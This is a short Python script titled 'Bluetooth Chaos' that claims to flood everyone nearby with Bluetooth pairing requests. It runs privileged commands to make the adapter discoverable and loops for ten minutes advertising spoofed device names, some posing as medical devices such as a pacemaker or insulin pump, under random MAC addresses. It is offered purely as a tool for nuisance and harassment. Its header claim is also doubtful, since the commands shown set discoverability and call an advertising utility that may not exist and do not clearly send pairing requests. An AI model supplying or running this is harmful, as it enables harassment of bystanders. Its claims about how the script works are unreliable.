#!/usr/bin/env python3
"""
Bluetooth Chaos - Spam everyone nearby with pairing requests
Works on Linux with bluez installed
"""

import subprocess
import random
import time
import threading

class BluetoothChaos:
    def __init__(self):
        self.device_names = [
            "Apple iPhone", "Samsung Galaxy", "Google Pixel",
            "Tesla Model 3", "Amazon Echo", "Google Home",
            "Smart Fridge", "Toothbrush", "Sex Toy",
            "Car Keys", "House Keys", "Neighbor's Phone",
            "Ex's Phone", "Mom's Phone", "Dad's Laptop",
            "Work Computer", "Boss's Phone", "Security Camera",
            "Drone Controller", "VR Headset", "Smart Watch",
            "Fitness Tracker", "Medical Device", "Pacemaker",
            "Insulin Pump", "Hearing Aid", "Glucose Monitor"
        ]
        
        self.mac_prefixes = [
            "00:1A:7D", "00:1B:63", "00:1C:B3",
            "00:1D:BA", "00:21:86", "00:22:64",
            "00:23:12", "00:24:01", "00:25:56"
        ]
    
    def generate_mac(self):
        prefix = random.choice(self.mac_prefixes)
        suffix = ":".join([f"{random.randint(0, 255):02x}" for _ in range(3)])
        return f"{prefix}:{suffix}"
    
    def setup_bluetooth(self):
        try:
            subprocess.run(["sudo", "hciconfig", "hci0", "up"], check=True)
            subprocess.run(["sudo", "hciconfig", "hci0", "piscan"], check=True)
            return True
        except:
            return False
    
    def start_spam(self, duration=300):
        print("[*] Starting Bluetooth pairing spam...")
        
        if not self.setup_bluetooth():
            print("[-] Failed to setup Bluetooth")
            return
        
        end_time = time.time() + duration
        
        while time.time() < end_time:
            device_name = random.choice(self.device_names)
            mac_address = self.generate_mac()
            
            print(f"[*] Advertising as: {device_name} ({mac_address})")
            
            try:
                cmd = [
                    "sudo", "bt-advertise",
                    "-d", device_name,
                    "-a", mac_address,
                    "-t", "10"
                ]
                subprocess.run(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            except:
                pass
            
            time.sleep(random.uniform(2, 10))
        
        print("[*] Bluetooth spam complete")

if __name__ == "__main__":
    chaos = BluetoothChaos()
    chaos.start_spam(600)  # Run for 10 minutes
